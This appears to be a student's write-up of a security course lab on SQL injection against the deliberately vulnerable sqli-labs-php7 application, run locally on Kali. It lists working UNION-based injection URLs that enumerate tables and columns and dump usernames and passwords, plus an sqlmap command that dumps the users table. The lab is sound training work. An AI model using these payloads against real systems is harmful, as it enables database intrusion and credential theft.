# Lab 9.1 SQLi Review

Note: Made week9 folder

## Preparation
* Mysqld configuration on Kali
```
sudo systemctl enable mysqld 
sudo systemctl start mysqld
sudo mysql_secure_installation
```
* Note, current root password for mysql is nothing so hit [Enter]
```
Switch to unix_socket authentication [Y/n] n
Change the root password? [Y/n] Y
Remove anonymous users? [Y/n] y
Disallow root login remotely? [Y/n] y
Remove test database and access to it? [Y/n] y
Reload privilege tables now? [Y/n] y
```
* clone the sqli-labs-php git repository
```
mkdir -p ~/week9 (DID THIS AT START OF LAB, SKIP)
cd ~/week9 (DID THIS AT START OF LAB, SKIP)
git clone https://github.com/skyblueee/sqli-labs-php7.git
cd sqli-labs-php7
```
* edit sql-connections/db-creds.inc
```
sudo nano sql-connections/db-creds.inc
```
![image](https://user-images.githubusercontent.com/60114072/200608065-6e6533ba-9c21-41f9-a4d0-f6dcf1b9c33f.png)
* for $dbuser, add a password, ```^x,y```

## start the application
* access the application and click on the Setup/reset Database for labs link.
```
pwd
php -S 127.0.0.1:8090 -t .
```
* open a browser web page, enter ```127.0.0.1:8090``` in search bar
![image](https://user-images.githubusercontent.com/60114072/200610340-f3d55c24-1aec-4373-8e76-a8a71b22aa06.png)
* open a browser web page, enter ```127.0.0.1:8090/sql-connections/setup-db.php``` in search bar
![image](https://user-images.githubusercontent.com/60114072/200627003-27b182ac-10b1-4012-8031-230c8a34b527.png)
![image](https://user-images.githubusercontent.com/60114072/200611236-ab161bb8-2e88-4931-8d19-3dffc77a598f.png)
![image](https://user-images.githubusercontent.com/60114072/200611459-d303e12b-3cac-4ab3-9659-ca7b2b724298.png)

## Deliverables
Add increased error handling and a debug statement for the raw sql as shown below.  By default php8 will suppress many of the error messages.
```
in kali terminal
cd /week9/sqli-labs-php7/Less-1
sudo nano index.php
```
* Add the following lines:
<img width="849" alt="Deliverable 0" src="https://user-images.githubusercontent.com/60114072/200628431-f7df5778-55f9-4568-afab-180bcbc9633f.png">

* Go through the following [SQLi walk through](https://dinohacks.blogspot.com/2019/09/audi-sqli-labs-lesson-1-walkthrough.html)
* Capture and label screenshots for:
```
cd /week9/sqli-labs-php7
php -S 127.0.0.1:8090 -t .
```
* Open chrome, enter ```127.0.0.1:8090``` in search bar, click on SQLI-LABS Page1(Basic Challenges), click on Less-1, enter the following web addresses in the search bar, you will only need to add everything after Less-1
<img width="1440" alt="Deliverable 0 5" src="https://user-images.githubusercontent.com/60114072/201456518-ddb64768-bc30-4a56-bbaf-998905941d84.png">


### Deliverable 1. Display the Login name and password for arbitrary user
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=1
``` 
<img width="1194" alt="Deliverable 1" src="https://user-images.githubusercontent.com/60114072/201424999-59c37dd6-0217-494d-abb9-0f4393b8c4fe.png">

### Deliverable 2. Error condition when number of columns are exceeded
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=1' order by 4%20--+
```
<img width="1350" alt="Deliverable 2 - Fatal Error" src="https://user-images.githubusercontent.com/60114072/201425032-0cbfe4eb-0a72-4717-88fa-9ac63d47cd7e.png">

### Deliverable 3. A Union select that displays your own value for login name and password
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,user(),database()%20--+
``` 
<img width="1190" alt="Deliverable 3" src="https://user-images.githubusercontent.com/60114072/201425054-8ca2c711-e6dd-46bb-82d2-cad1d7be1a04.png">

### Deliverable 4. Another union that displays the mysql user and database
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--+
```
<img width="1196" alt="Deliverable 4" src="https://user-images.githubusercontent.com/60114072/201425137-c3f01916-dc99-4531-87e9-3637622a371c.png">

### Deliverable 5. A union that dumps all the tables in the current database
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database()--+
``` 
<img width="1291" alt="Deliverable 5" src="https://user-images.githubusercontent.com/60114072/201425161-e1283e9e-cd00-4407-8703-110002a451dc.png">

### Deliverable 6. A union that dumps all the usernames and passwords
* Open chrome, enter the following in search bar
```
127.0.0.1:8090/Less-1/?id=-1' union select 1,group_concat(username),group_concat(password) from users --+
```
<img width="1440" alt="Deliverable 6" src="https://user-images.githubusercontent.com/60114072/201425179-ac11e0cf-3cfb-4688-bd27-77741bb7d1c3.png">

### Deliverable 7.  Figure out how to run sqlmap against the vulnerable uri:  http://127.0.0.1:8090/Less-1?id=1
* Run this using Medium Difficulty and Intermediate Enumeration.
* Figure out how to dump the contents of the users table in the security database.
* Provide a screenshot showing the results of dumping the user's table.

```
sqlmap -u http://127.0.0.1:8090/Less-1/?id=1 -T users --level 2 --risk 2 --dump
```
<img width="599" alt="Deliverable 7a" src="https://user-images.githubusercontent.com/60114072/201427004-187081dc-63c4-49a3-98ce-ff21dd18e21a.png">

* Deliverable 7:
<img width="595" alt="Deliverable 7" src="https://user-images.githubusercontent.com/60114072/201427014-51af75c4-7907-4d11-860c-13a17a5e4adf.png">
